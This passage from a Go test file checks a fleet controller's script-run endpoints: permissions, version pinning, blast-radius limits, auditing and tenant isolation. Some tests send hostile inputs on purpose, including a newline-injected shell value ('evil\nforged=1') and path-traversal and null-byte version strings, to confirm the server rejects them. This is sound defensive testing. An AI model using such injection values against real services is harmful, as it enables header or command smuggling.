func TestGetRunJobs_ReturnsCorrectDeviceAndExecutionIDs(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "device-A", TenantID: "test-tenant"},
		{ID: "device-B", TenantID: "test-tenant"},
	}
	server, _, queue := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "check", "1.0.0", "echo check\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	// Create the run
	rec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "check",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, rec.Code)

	var createResp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	// Query the jobs
	jobsRec := getRunJobs(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, jobsRec.Code, "body: %s", jobsRec.Body.String())

	var jobsResp APIResponse
	require.NoError(t, json.Unmarshal(jobsRec.Body.Bytes(), &jobsResp))
	items, ok := jobsResp.Data.([]interface{})
	require.True(t, ok, "response data must be an array")
	require.Len(t, items, 2, "must return one job per matched steward")

	// Cross-check each job's device_id and execution_id against the queue
	jobsByDevice := map[string]map[string]interface{}{}
	for _, item := range items {
		m := item.(map[string]interface{})
		deviceID, _ := m["device_id"].(string)
		jobsByDevice[deviceID] = m
	}

	for _, deviceID := range []string{"device-A", "device-B"} {
		j, found := jobsByDevice[deviceID]
		require.True(t, found, "job for %s must exist", deviceID)

		executionID, _ := j["execution_id"].(string)
		assert.NotEmpty(t, executionID, "execution_id must not be empty for %s", deviceID)

		// The execution_id in the job record must match the one in the queue
		queued := queue.PeekForDevice(deviceID)
		require.Len(t, queued, 1, "%s must have one queued execution", deviceID)
		assert.Equal(t, executionID, queued[0].ExecutionID,
			"job execution_id must match queued execution for %s", deviceID)
	}
}

// TestGetRunJobs_RejectedJobNamesTheStewardReason verifies that a script job the
// controller ended because the steward refused its execute_script reads back
// failed, with result_code "rejected" and a result_detail that names the
// steward's reason code.
func TestGetRunJobs_RejectedJobNamesTheStewardReason(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-rej", TenantID: "test-tenant"}}
	server, manager, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "check", "1.0.0", "echo check\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	rec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "check",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	var createResp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	require.NoError(t, manager.RecordJobRejected(context.Background(), runID, jobs[0].JobID, jobs[0].ExecutionID, "unauthenticated"))

	jobsRec := getRunJobs(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, jobsRec.Code, jobsRec.Body.String())
	var jobsResp struct {
		Data []map[string]interface{} `json:"data"`
	}
	require.NoError(t, json.Unmarshal(jobsRec.Body.Bytes(), &jobsResp))
	require.Len(t, jobsResp.Data, 1)
	job := jobsResp.Data[0]
	assert.Equal(t, "failed", job["status"])
	assert.Equal(t, "rejected", job["result_code"])
	assert.Equal(t, "rejected by steward: unauthenticated", job["result_detail"])
	assert.Equal(t, "rejected by steward: unauthenticated", job["stderr"])
	assert.EqualValues(t, 1, job["exit_code"])
}

// ---- [REQUIRED TEST] Permission gates ---------------------------------------

// TestRunEndpoints_PermissionGates verifies that POST/DELETE require
// steward:execute-scripts and GET requires steward:read-scripts.
func TestRunEndpoints_PermissionGates(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-perm", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)

	readOnlyPrincipal := runPrincipal("read-only-caller", []string{"steward:read-scripts"}, "test-tenant")
	execOnlyPrincipal := runPrincipal("exec-only-caller", []string{"steward:execute-scripts"}, "test-tenant")
	execOnlyKey := NewTestKey(t, server, []string{"steward:execute-scripts"})
	storeRunScript(t, server, "test-tenant", "perm-test", "1.0.0", "echo perm\n")

	// POST /runs/script requires execute-scripts
	rec := postRunScript(t, server, readOnlyPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "perm-test",
		"script_version": "1.0.0",
	})
	assert.Equal(t, http.StatusForbidden, rec.Code, "POST /runs/script must require execute-scripts")

	// POST /runs/command requires execute-scripts
	rec = postRunCommand(t, server, readOnlyPrincipal, map[string]interface{}{
		"target":  "all",
		"content": base64.StdEncoding.EncodeToString([]byte("echo hi")),
		"shell":   "bash",
	})
	assert.Equal(t, http.StatusForbidden, rec.Code, "POST /runs/command must require execute-scripts")

	// GET /runs/{run_id} requires read-scripts
	// Create a run first with exec key
	createRec := postRunScript(t, server, execOnlyPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "perm-test",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, createRec.Code)
	var createResp APIResponse
	require.NoError(t, json.Unmarshal(createRec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	rec = getRun(t, server, execOnlyKey, runID)
	assert.Equal(t, http.StatusForbidden, rec.Code, "GET /runs/{id} must require read-scripts")

	rec = getRunJobs(t, server, execOnlyKey, runID)
	assert.Equal(t, http.StatusForbidden, rec.Code, "GET /runs/{id}/jobs must require read-scripts")

	// DELETE requires execute-scripts
	rec = deleteRun(t, server, readOnlyPrincipal, runID)
	assert.Equal(t, http.StatusForbidden, rec.Code, "DELETE /runs/{id} must require execute-scripts")
}

// ---- DELETE /api/v1/runs/{run_id} ------------------------------------------

// TestDeleteRun_Success verifies that DELETE on a non-terminal run returns 200
// and the run is cancelled.
func TestDeleteRun_Success(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-del", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "cleanup", "1.0.0", "echo cleanup\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	// Create a run
	createRec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "cleanup",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, createRec.Code)
	var createResp APIResponse
	require.NoError(t, json.Unmarshal(createRec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	// Cancel it
	delRec := deleteRun(t, server, execPrincipal, runID)
	require.Equal(t, http.StatusOK, delRec.Code, "DELETE must return 200 for a non-terminal run; body: %s", delRec.Body.String())

	var delResp APIResponse
	require.NoError(t, json.Unmarshal(delRec.Body.Bytes(), &delResp))
	data, ok := delResp.Data.(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, true, data["cancelled"], "response must include cancelled: true")

	// Verify the run is durably cancelled via the read endpoint.
	getResp := getRun(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, getResp.Code)
	var runResp APIResponse
	require.NoError(t, json.Unmarshal(getResp.Body.Bytes(), &runResp))
	runData, ok := runResp.Data.(map[string]interface{})
	require.True(t, ok, "GET response data must be an object")
	assert.Equal(t, "cancelled", runData["status"], "run status must be 'cancelled' after DELETE")
}

// TestDeleteRun_NotFound verifies that DELETE on an unknown run returns 404.
func TestDeleteRun_NotFound(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := deleteRun(t, server, execPrincipal, "no-such-run-id")
	assert.Equal(t, http.StatusNotFound, rec.Code, "DELETE on unknown run must return 404")

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "NOT_FOUND", resp.Error.Code)
}

// TestDeleteRun_AlreadyTerminal verifies that DELETE on a completed run returns 409.
func TestDeleteRun_AlreadyTerminal(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-term", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "term-test", "1.0.0", "echo term-test\n")

	// Create and cancel a run (so it's in a terminal state)
	createRec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "term-test",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, createRec.Code)
	var createResp APIResponse
	require.NoError(t, json.Unmarshal(createRec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	// Cancel it once
	require.Equal(t, http.StatusOK, deleteRun(t, server, execPrincipal, runID).Code)

	// Cancel it again — must return 409
	rec := deleteRun(t, server, execPrincipal, runID)
	assert.Equal(t, http.StatusConflict, rec.Code, "DELETE on terminal run must return 409")

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "ALREADY_TERMINAL", resp.Error.Code)
}

// ---- GET /api/v1/runs/{run_id} ----------------------------------------------

func TestGetRun_Found(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-get", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "get-test", "1.0.0", "echo get-test\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	createRec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "get-test",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, createRec.Code)
	var createResp APIResponse
	require.NoError(t, json.Unmarshal(createRec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	rec := getRun(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, rec.Code, "body: %s", rec.Body.String())

	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	data, ok := resp.Data.(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, runID, data["run_id"])
}

func TestGetRun_NotFound(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	apiKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	rec := getRun(t, server, apiKey, "nonexistent-run")
	assert.Equal(t, http.StatusNotFound, rec.Code)
}

func TestPostRunScript_UnsupportedShell_ReturnsBadRequest(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "s1",
		"script_version": "1.0.0",
		"shell":          "evil\nforged=1",
	})
	assert.Equal(t, http.StatusBadRequest, rec.Code)
	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "UNSUPPORTED_SHELL", resp.Error.Code)
	assert.NotContains(t, resp.Error.Message, "\n")
}

// ---- POST /api/v1/runs/command ----------------------------------------------

func TestPostRunScript_MissingScriptID_ReturnsBadRequest(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target": "all",
		// script_id intentionally omitted
	})
	assert.Equal(t, http.StatusBadRequest, rec.Code, "POST /runs/script without script_id must return 400")

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "MISSING_SCRIPT_ID", resp.Error.Code)
}

// TestPostRunScript_MissingScriptVersion_RefusedAndNothingCreated [REQUIRED TEST]:
// a library run names the exact version; an absent, empty or blank script_version
// is refused before any run or queued execution exists, although the script is in
// the library and the request would otherwise succeed.
func TestPostRunScript_MissingScriptVersion_RefusedAndNothingCreated(t *testing.T) {
	for name, body := range map[string]map[string]interface{}{
		"key absent": {"target": "id:steward-pin", "script_id": "deploy"},
		"empty":      {"target": "id:steward-pin", "script_id": "deploy", "script_version": ""},
		"whitespace": {"target": "id:steward-pin", "script_id": "deploy", "script_version": "   "},
	} {
		t.Run(name, func(t *testing.T) {
			server, manager, queue := setupRunServer(t, pinStewards())
			storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")

			rec := postRunScript(t, server, pinCaller(), body)
			assert.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
			assert.Equal(t, "MISSING_SCRIPT_VERSION", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// TestPostRunScript_NonExactVersion_Refused [REQUIRED TEST]: a script_version that
// is not one exact canonical version is refused with 400 before anything is created,
// even though the script is in the library and "latest" would otherwise resolve.
func TestPostRunScript_NonExactVersion_Refused(t *testing.T) {
	for _, version := range []string{"latest", "v1.0.0", "1.0", "^1.0.0", "1.0.0+build", "../1.0.0", "01.0.0", "1/0", "1.0\x00", "1.0.", " 1.0.0"} {
		t.Run(version, func(t *testing.T) {
			server, manager, queue := setupRunServer(t, pinStewards())
			storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")

			rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
				"target": "id:steward-pin", "script_id": "deploy", "script_version": version,
			})
			assert.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
			assert.Equal(t, "INVALID_SCRIPT_VERSION", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// TestPostRunScript_PrereleaseVersionAcceptedWhenStored: an exact prerelease version
// is a valid pin.
func TestPostRunScript_PrereleaseVersionAcceptedWhenStored(t *testing.T) {
	server, _, _ := setupRunServer(t, pinStewards())
	storeRunScript(t, server, pinTenant, "deploy", "1.0.0-rc.1", "echo rc\n")
	rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0-rc.1",
	})
	assert.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
}

// TestPostRunScript_ExactVersionRunsThatVersionWhenNewerExists [REQUIRED TEST]: the
// run is pinned to the version the operator named, not to the newer latest.
func TestPostRunScript_ExactVersionRunsThatVersionWhenNewerExists(t *testing.T) {
	server, _, queue := setupRunServer(t, pinStewards())
	v1 := storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")
	v2 := storeRunScript(t, server, pinTenant, "deploy", "1.1.0", "echo two\n")
	require.NotEqual(t, v1.Hash, v2.Hash)

	rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	runID := runIDOf(t, rec)

	run := dataOf[map[string]interface{}](t, getRun(t, server, NewTestKey(t, server, []string{"steward:read-scripts"}), runID))
	assert.Equal(t, "1.0.0", run["script_version"])
	assert.Equal(t, "1.0.0", run["script_version_requested"])
	assert.Equal(t, v1.Hash, run["script_hash"])

	queued := queue.PeekForDevice("steward-pin")
	require.NotEmpty(t, queued)
	prepared := deliverRunScript(t, queue, "steward-pin")
	assert.Equal(t, "1.0.0", prepared.ScriptVersion)
	assert.Equal(t, "echo one\n", prepared.ScriptContent)
}

func TestPostRunCommand_TwoStewardFanout(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "cmd-dev-1", TenantID: "test-tenant"},
		{ID: "cmd-dev-2", TenantID: "test-tenant"},
	}
	server, manager, queue := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rawContent := []byte("#!/bin/bash\necho hello")
	content := base64.StdEncoding.EncodeToString(rawContent)
	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", []string{"cmd-dev-1", "cmd-dev-2"})))
	require.Equal(t, http.StatusOK, rec.Code, "body: %s", rec.Body.String())

	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID := resp.Data.(map[string]interface{})["run_id"].(string)
	assert.NotEmpty(t, runID)

	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 2)

	// Inline content must be in queue metadata
	for _, deviceID := range []string{"cmd-dev-1", "cmd-dev-2"} {
		queued := queue.PeekForDevice(deviceID)
		require.Len(t, queued, 1, "%s must have one queued execution", deviceID)
		assert.Equal(t, "#!/bin/bash\necho hello",
			queued[0].Metadata["inline_script_content"],
			"inline content must be in metadata for %s", deviceID)
	}
}

func TestPostRunCommand_InvalidBase64_ReturnsBadRequest(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := postRunCommand(t, server, execPrincipal, map[string]interface{}{
		"target":  "all",
		"content": "not-valid-base64!!!",
		"shell":   "bash",
	})
	assert.Equal(t, http.StatusBadRequest, rec.Code)
}

func TestPostRunCommand_MissingContent_ReturnsBadRequest(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := postRunCommand(t, server, execPrincipal, map[string]interface{}{
		"target": "all",
		"shell":  "bash",
	})
	assert.Equal(t, http.StatusBadRequest, rec.Code)
}

// ---- [REQUIRED TEST] Blast-radius bound (Issue #3698) -----------------------

// TestPostRunCommand_ExceedsBlastRadius_Rejected is the primary [REQUIRED TEST]:
// a validly signed payload — correct signature, correct payload-signing credential,
// everything else legitimate — whose resolved Targets list exceeds the caller's
// tenant bound is rejected at submission. The signature being good is the whole
// point: a bound that only stops malformed or unsigned requests is not a bound.
func TestPostRunCommand_ExceedsBlastRadius_Rejected(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "blast-steward-1", TenantID: "test-tenant"},
		{ID: "blast-steward-2", TenantID: "test-tenant"},
		{ID: "blast-steward-3", TenantID: "test-tenant"},
	}
	server, _, queue := setupRunServer(t, stewards)

	blastStore := newTestBlastRadiusPolicyStore()
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "test-tenant", MaxTargets: ptrInt(2),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"test-tenant": {"test-tenant"},
	}))

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	targets := []string{"blast-steward-1", "blast-steward-2", "blast-steward-3"}
	rawContent := []byte("#!/bin/bash\necho hi")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))

	require.Equal(t, http.StatusBadRequest, rec.Code,
		"a validly signed payload over the tenant's blast-radius bound must be hard rejected; body: %s", rec.Body.String())
	assert.Contains(t, rec.Body.String(), "BLAST_RADIUS_EXCEEDED")

	for _, id := range targets {
		assert.Empty(t, queue.PeekForDevice(id), "a rejected-for-blast-radius dispatch must never reach the execution queue for %s", id)
	}
}

// TestPostRunCommand_ChildTenantNarrowerOverride_Enforced is the second [REQUIRED
// TEST]: a child tenant's narrower override is enforced even when the parent
// tenant's default would have allowed the request — direct proof of root-to-leaf
// inheritance, not just the raw cap.
func TestPostRunCommand_ChildTenantNarrowerOverride_Enforced(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "child-steward-1", TenantID: "client-1"},
		{ID: "child-steward-2", TenantID: "client-1"},
	}
	server, _, queue := setupRunServer(t, stewards)
	seedTenantTree(t, server) // real tenants: root > msp-a > client-1

	blastStore := newTestBlastRadiusPolicyStore()
	// Parent ("msp-a") allows up to 10 targets; child narrows it to 1.
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "msp-a", MaxTargets: ptrInt(10),
	}))
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "client-1", MaxTargets: ptrInt(1),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"client-1": {"root", "msp-a", "client-1"},
	}))

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "client-1")
	// Two targets: within the parent's default of 10, but over the child's own
	// override of 1 — this must be rejected only if the child's narrower value
	// (not the parent's) actually governs resolution.
	targets := []string{"child-steward-1", "child-steward-2"}
	rawContent := []byte("echo hi")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))

	require.Equal(t, http.StatusBadRequest, rec.Code,
		"the child tenant's narrower override must be enforced even though the parent's default would allow this request; body: %s", rec.Body.String())
	assert.Contains(t, rec.Body.String(), "BLAST_RADIUS_EXCEEDED")
	assert.Empty(t, queue.PeekForDevice("child-steward-1"))
}

// TestPostRunCommand_RejectedBlastRadius_AuditedAsBoundViolation is the third
// [REQUIRED TEST]: a rejected-for-blast-radius request still produces an audit
// record naming it as a bound violation, not silently dropped from the trail.
func TestPostRunCommand_RejectedBlastRadius_AuditedAsBoundViolation(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "audit-steward-1", TenantID: "test-tenant"},
		{ID: "audit-steward-2", TenantID: "test-tenant"},
	}
	server, _, _ := setupRunServer(t, stewards)

	blastStore := newTestBlastRadiusPolicyStore()
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "test-tenant", MaxTargets: ptrInt(1),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"test-tenant": {"test-tenant"},
	}))

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	targets := []string{"audit-steward-1", "audit-steward-2"}
	rawContent := []byte("echo audit-me")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))
	require.Equal(t, http.StatusBadRequest, rec.Code, "body: %s", rec.Body.String())

	require.NoError(t, server.auditManager.Flush(context.Background()))
	entries, err := server.auditManager.QueryEntries(context.Background(), &business.AuditFilter{TenantID: "test-tenant"})
	require.NoError(t, err)

	var found *business.AuditEntry
	for _, e := range entries {
		if e.Action == "operator_payload.dispatch" {
			found = e
			break
		}
	}
	require.NotNil(t, found, "a rejected-for-blast-radius dispatch must still produce an audit record")
	assert.Equal(t, business.AuditResultDenied, found.Result, "the audit record must name this a denial, not a silent no-op")
	require.NotNil(t, found.Details)
	reason, _ := found.Details["rejection_reason"].(string)
	assert.Contains(t, reason, "exceeds tenant bound", "the record must name the rejection as a blast-radius bound violation")
	// The payload is identified by digest, never stored verbatim: an investigator
	// holding a candidate payload can confirm it is the one dispatched, while an
	// operator payload carrying an inline credential never reaches the audit store.
	wantDigest := sha256.Sum256([]byte("echo audit-me"))
	assert.Equal(t, hex.EncodeToString(wantDigest[:]), found.Details["payload_sha256"],
		"the audit record must identify the payload by its SHA-256 digest")
	assert.Equal(t, "13", found.Details["payload_bytes"],
		"the audit record must carry the payload byte length")
	assert.NotContains(t, found.Details, "payload",
		"the audit record must never carry the literal payload text")
}

// ---- Tenant isolation (IDOR prevention) -------------------------------------

// TestRunEndpoints_TenantIsolation verifies that a principal in one tenant cannot
// read or cancel runs belonging to another tenant. GET and DELETE must return 404
// (not 403) to avoid leaking cross-tenant run existence.
func TestRunEndpoints_TenantIsolation(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-iso", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)

	// Create a run as the default test-tenant (tenantID = "test-tenant")
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "iso-test", "1.0.0", "echo iso\n")
	createRec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "iso-test",
		"script_version": "1.0.0",
	})
	require.Equal(t, http.StatusOK, createRec.Code)
	var createResp APIResponse
	require.NoError(t, json.Unmarshal(createRec.Body.Bytes(), &createResp))
	runID := createResp.Data.(map[string]interface{})["run_id"].(string)

	// A second tenant's API key (different tenantID) must not be able to read the run.
	// NewEphemeralTestKey allows specifying a tenantID.
	otherReadKey := NewEphemeralTestKey(t, server, []string{"steward:read-scripts"}, "other-tenant", 5*60*1000000000)
	rec := getRun(t, server, otherReadKey, runID)
	assert.Equal(t, http.StatusNotFound, rec.Code, "cross-tenant GET must return 404")

	// Cross-tenant jobs listing must also return 404.
	rec = getRunJobs(t, server, otherReadKey, runID)
	assert.Equal(t, http.StatusNotFound, rec.Code, "cross-tenant GET jobs must return 404")

	// Cross-tenant DELETE must return 404.
	otherExecPrincipal := runPrincipal("other-tenant-exec-caller", []string{"steward:execute-scripts"}, "other-tenant")
	rec = deleteRun(t, server, otherExecPrincipal, runID)
	assert.Equal(t, http.StatusNotFound, rec.Code, "cross-tenant DELETE must return 404")
}

// TestRunVisibleTo_AssuranceBoundary is a table-driven regression test for the
// runAccess helper (handlers_runs.go), migrated to ctxkeys.TenantScope
// (Issue #4335) confirming that the Assurance-based isolation gate is
// byte-for-byte equivalent to the deleted IsAdmin check:
//   - AssuranceBasic (admin) principal always sees the run regardless of tenant.
//   - AssuranceMachine (API key / relay-grant) principal sees only same-tenant runs.
//   - Relay-grant principals (AssuranceMachine) cannot see another tenant's run.
func TestRunVisibleTo_AssuranceBoundary(t *testing.T) {
	server := setupTestServer(t)
	run := &controllerrun.RunRecord{RunID: "r1", TenantID: "tenant-a"}

	cases := []struct {
		name    string
		scope   ctxkeys.TenantScope
		wantVis bool
	}{
		{
			// Admin callers (mTLS, root scope) have unrestricted access. In real
			// requests, scope comes from ctxkeys.TenantScopeKey — for admins that
			// is ctxkeys.NewRootScope() (unrestricted).
			name:    "AssuranceBasic_admin_any_tenant",
			scope:   ctxkeys.NewRootScope(),
			wantVis: true,
		},
		{
			name:    "AssuranceMachine_same_tenant",
			scope:   ctxkeys.NewTenantScope("tenant-a"),
			wantVis: true,
		},
		{
			name:    "AssuranceMachine_cross_tenant_hidden",
			scope:   ctxkeys.NewTenantScope("tenant-b"),
			wantVis: false,
		},
		{
			// Defense-in-depth: relay-grant scope (tenant-b scoped) must not see a
			// tenant-a run even if the grant's tenant were somehow wrong.
			name:    "relay_grant_cross_tenant_hidden",
			scope:   ctxkeys.NewTenantScope("tenant-b"),
			wantVis: false, // run.TenantID=tenant-a ≠ scope.Path()=tenant-b
		},
		{
			// Unset scope (plumbing bug — no explicit scope was ever established)
			// must be refused, never treated as unrestricted (Issue #4316/#4335).
			name:    "unset_scope_refused",
			scope:   ctxkeys.TenantScope{},
			wantVis: false,
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			got := server.runAccess(context.Background(), tc.scope, run, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed
			assert.Equal(t, tc.wantVis, got,
				"runAccess(scope=%+v, run{TenantID=%q})", tc.scope, run.TenantID)
		})
	}
}

// TestRunVisibleTo_SessionPrincipal_CrossTenantBlocked verifies the fix for Issue
// #3143: a session-authenticated principal has GlobalScope=true (set by middleware)
// even when scoped to a specific tenant. Before the fix, the GlobalScope flag caused
// runAccess to return true for any run regardless of the caller's tenant. After
// the fix, only the caller's ctxkeys.TenantScope (Issue #4335) governs access.
func TestRunVisibleTo_SessionPrincipal_CrossTenantBlocked(t *testing.T) {
	server := setupTestServer(t)

	// A web-session principal's scope, as middleware.go builds it (tenant-a scoped) —
	// GlobalScope is a permission-breadth flag, not a tenant-scope override.
	scope := ctxkeys.NewTenantScope("tenant-a")

	runOwnTenant := &controllerrun.RunRecord{RunID: "r-own", TenantID: "tenant-a"}
	runOtherTenant := &controllerrun.RunRecord{RunID: "r-other", TenantID: "tenant-b"}

	assert.True(t, server.runAccess(context.Background(), scope, runOwnTenant, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed,
		"session principal must see runs belonging to their own tenant")
	assert.False(t, server.runAccess(context.Background(), scope, runOtherTenant, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed,
		"session principal must NOT see runs belonging to a different tenant (Issue #3143)")
}

// ── [REQUIRED TEST] GlobalScope ⊥ Assurance independence (Issue #2787) ───────

// TestGlobalScope_IndependentOfAssurance proves that GlobalScope and Assurance
